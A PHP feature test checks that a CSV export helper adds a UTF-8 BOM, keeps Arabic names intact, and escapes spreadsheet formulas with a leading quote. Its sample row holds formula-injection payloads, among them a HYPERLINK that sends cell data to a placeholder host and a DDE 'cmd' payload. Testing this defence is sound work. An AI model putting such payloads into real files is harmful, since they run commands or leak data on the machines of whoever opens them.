<?php

namespace Tests\Feature;

use App\Support\Csv;
use Tests\TestCase;

class CsvExportTest extends TestCase
{
    public function test_exports_open_in_excel_with_arabic_and_without_live_formulas(): void
    {
        ob_start();
        $handle = Csv::open();
        Csv::row($handle, ['أحمد علي', '=HYPERLINK("http://x/?"&B2,"click")', '@SUM(A1)', "+cmd|' /C calc'!A0", '-12.50', 350]);
        fclose($handle);
        $csv = ob_get_clean();

        $this->assertStringStartsWith("\xEF\xBB\xBF", $csv);
        $this->assertStringContainsString('أحمد علي', $csv);
        $this->assertStringContainsString("\"'=HYPERLINK(", $csv);
        $this->assertStringContainsString("'@SUM(A1)", $csv);
        $this->assertStringContainsString("'+cmd|", $csv);
        // Numbers stay numbers.
        $this->assertStringContainsString(',-12.50,350', $csv);
    }
}
